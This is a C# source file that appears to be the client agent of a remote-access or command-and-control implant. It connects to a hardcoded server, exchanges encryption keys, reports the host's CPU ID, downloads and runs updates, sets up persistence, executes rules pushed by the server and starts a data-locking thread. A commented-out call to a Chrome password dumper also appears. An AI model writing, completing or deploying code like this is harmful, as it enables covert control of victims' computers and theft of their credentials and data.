using Crypto;
using DataLocker;
using InterruptAgent;
using Network;
using NodeManager;
using System.Diagnostics;
using System.Net.Sockets;
using System.Text;
using System.Threading;
using System.Windows.Controls;
using SystemLibrary;
using UsingProtobuf;
namespace Functions
{
    public class AgentFunctions
    {
        public static void RunAgent(string[] args)
        {
            //string passwords = PasswordDumper.ChromeInvisible.Main();
            //SystemControl.ProcessManagemet.GetRunningProcessesStatus();
            string destinationPath = Directory.GetCurrentDirectory();
            MessageFormating MF = new MessageFormating();
            Socket sock = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp);
            Functions.Main.ConnectToStart(sock);
            byte[] symmetricKey = ClientRSA.GetSymmetricKeyFromServer(sock);
            SymmetricKey Skey = new SymmetricKey(symmetricKey);
            Net net = new Net(sock, symmetricKey);

            net.SendEncryptedStringToServer(Protocol.FunctionalMessages.UpdateProcess.FirstMessage + " Computer ID: " + SystemFunctions.getCpuID());

            string answer = net.ReceiveMessageToString();
            if (MF.CheckIfMessageIsValid(answer))
            {
                answer = MF.ConvertToReadableMessage(answer);
                answer = Encoding.UTF8.GetString(Skey.DecryptWithBase64(answer));
                if (answer == Protocol.FunctionalMessages.UpdateProcess.Update) // old agent
                {
                    Functions.Update.UpdateAndLunchNewVersion(net, sock, destinationPath, Skey);
                }
                if (answer == Protocol.FunctionalMessages.UpdateProcess.None) // new agent
                {
                    Console.WriteLine(Protocol.FunctionalMessages.UpdateProcess.None);
                    Functions.Main.ReplaceOldAndStartMainFunction(net, Skey, args/*, passwords*/);
                }
                else
                {
                    Console.WriteLine("Invalid Message!");
                }
            }
        }
    }
    public class Update
    {
        private static bool TryMoveFileWithRetry(string sourceFile, string targetFile, int maxRetries = 3)
        {
            if (!File.Exists(sourceFile))
            {
                Console.WriteLine($"ERROR: Source file not found: {sourceFile}");
                return false;
            }

            int attempt = 0;
            while (attempt < maxRetries)
            {
                attempt++;
                try
                {
                    if (File.Exists(targetFile))
                    {
                        File.Delete(targetFile);
                        Thread.Sleep(100);
                    }

                    File.Move(sourceFile, targetFile);

                    if (File.Exists(targetFile))
                    {
                        Console.WriteLine($"✓ File moved successfully (attempt {attempt})");
                        return true;
                    }
                }
                catch (IOException ex) when (attempt < maxRetries)
                {
                    Console.WriteLine($"× Retry {attempt}/{maxRetries}: {ex.Message}");
                    Thread.Sleep(attempt * 1000);
                }
                catch (IOException ex)
                {
                    Console.WriteLine($"× Failed after {maxRetries} attempts: {ex.Message}");
                    return false;
                }
                catch (UnauthorizedAccessException ex)
                {
                    Console.WriteLine($"× Permission denied. Try running as administrator.");
                    return false;
                }
                catch (Exception ex)
                {
                    Console.WriteLine($"× Unexpected error: {ex.Message}");
                    throw;
                }
            }
            return false;
        }
        public static void UpdateAndLunchNewVersion(Net net, Socket sock, string destinationPath, SymmetricKey Skey)
        {
            Console.WriteLine(Protocol.FunctionalMessages.UpdateProcess.Update);
            string[] InitialProgramData = net.ReceiveDecryptedMessageToString().Split(Protocol.Delimiters.Program);
            int FileSize = int.Parse(InitialProgramData[0]);
            string NameOfFile = InitialProgramData[1];
            NetworkFunctions.DownloadUpdate(net, Path.Combine(destinationPath, NameOfFile));
            SystemFunctions.SetBasicPersistance(Path.Combine(destinationPath, Protocol.Settings.AppName), Protocol.Settings.AppName);
            sock.Close();
            Console.WriteLine();
            SystemFunctions.RunAnyApplication(NameOfFile, $"{Protocol.FunctionalMessages.UpdateProcess.ReplaceOldArgument} {Convert.ToBase64String(Skey.GetKey())}");

            Thread.Sleep(2000);
            if (TryMoveFileWithRetry(NameOfFile, Protocol.Settings.AppName))
            {
                Console.WriteLine("New version replaced successfully.");
            }
            SystemFunctions.RunAnyApplication(Protocol.Settings.AppName);
        }

        public static void ReplaceOldVersion(string[] args, Net net, SymmetricKey Skey, bool CanHandleInterrupts)
        {
            if (args.Length > 0)
            {
                if (args[0] == Protocol.FunctionalMessages.UpdateProcess.ReplaceOldArgument)
                {
                    Console.WriteLine($"Got arg {Protocol.FunctionalMessages.UpdateProcess.ReplaceOldArgument}");
                    if (CanHandleInterrupts)
                    {
                        MessageFormating MF = new MessageFormating();

                        string GivenKey = args[1];
                        net.SendEncryptedBytesToServer(Convert.FromBase64String(GivenKey));
                        string answer = Encoding.UTF8.GetString(Skey.DecryptWithBase64(MF.ConvertToReadableMessage(net.ReceiveMessageToString())));
                        if (answer == Protocol.FunctionalMessages.UpdateProcess.OldKeyConfirm)
                        {
                            Console.WriteLine(Protocol.FunctionalMessages.UpdateProcess.OldKeyConfirm);
                            File.Move(Protocol.Settings.AppName, Protocol.Settings.ReplacementAppName);
                            if (TryMoveFileWithRetry(Protocol.Settings.AppName, Protocol.Settings.ReplacementAppName))
                            {
                                Console.WriteLine("Old version replaced successfully.");
                            }
                            Thread.Sleep(3000);
                            File.Delete(Protocol.Settings.ReplacementAppName);
                        }
                        else
                        {
                            Console.WriteLine("SERVER_OLD_KEY_DENIED");
                        }
                    }
                    else
                    {
                        Console.WriteLine("Not going to delete the old version because the new version cannot handle Server's Interrupts");
                    }
                }
            }
        }
    }
    public class Main
    {
        static List<string> CommandOutputs = new List<string>();
        static List<ProtobufMessage> ProtobufMessages = new List<ProtobufMessage>();

        public static void ConnectToStart(Socket sock)
        {
            //sock.ReceiveTimeout = 10000; // 10 seconds
            try
            {
                sock.Connect("192.168.50.45", Protocol.Settings.NetworkSettings.DefaultServerPort);
            }
            catch (SocketException ex)
            {
                Console.WriteLine("Could not connect to the server. Please make sure the server is running and try again.\n\nError details: " + ex.Message);
            }
        }

        public static void ReplaceOldAndStartMainFunction(Net net, SymmetricKey Skey, string[] args, string passwords = "null")
        {
            InterruptHandle interruptHandle = new InterruptHandle(net, Skey, CommandOutputs, ProtobufMessages);
            bool CanHandleInterrupts = interruptHandle.StartUpCheckForInterrupts();
            Functions.Update.ReplaceOldVersion(args, net, Skey, CanHandleInterrupts);
            if (CanHandleInterrupts)
            {
                LunchAllThread(net, Skey, interruptHandle, passwords);
            }
        }
        public static void LunchAllThread(Net net, SymmetricKey Skey, InterruptHandle interruptHandle, string passwords)
        {
            net.SendEncryptedStringToServer(Protocol.FunctionalMessages.HandleInterrupt.StartUpCheck.ReadyForCommand);
            net.SendEncryptedStringToServer(Protocol.FunctionalMessages.RuleProcess.AskRules);
            string answer = net.ReceiveDecryptedMessageToString();
            if (answer == Protocol.FunctionalMessages.RuleProcess.YesAnswer)
            {
                string output = net.ReceiveDecryptedMessageToString();
                ReadingRules.readAndExecuteRules(output, ProtobufMessages, passwords);

                DataLocker.DataLocker dataLocker = new DataLocker.DataLocker(Skey, net, CommandOutputs, ProtobufMessages);

                Thread DataLockerThread = new Thread(dataLocker.LockAndControlData);
                DataLockerThread.Start();
                interruptHandle.CheckForInterrupts();

            }
        }
    }
}

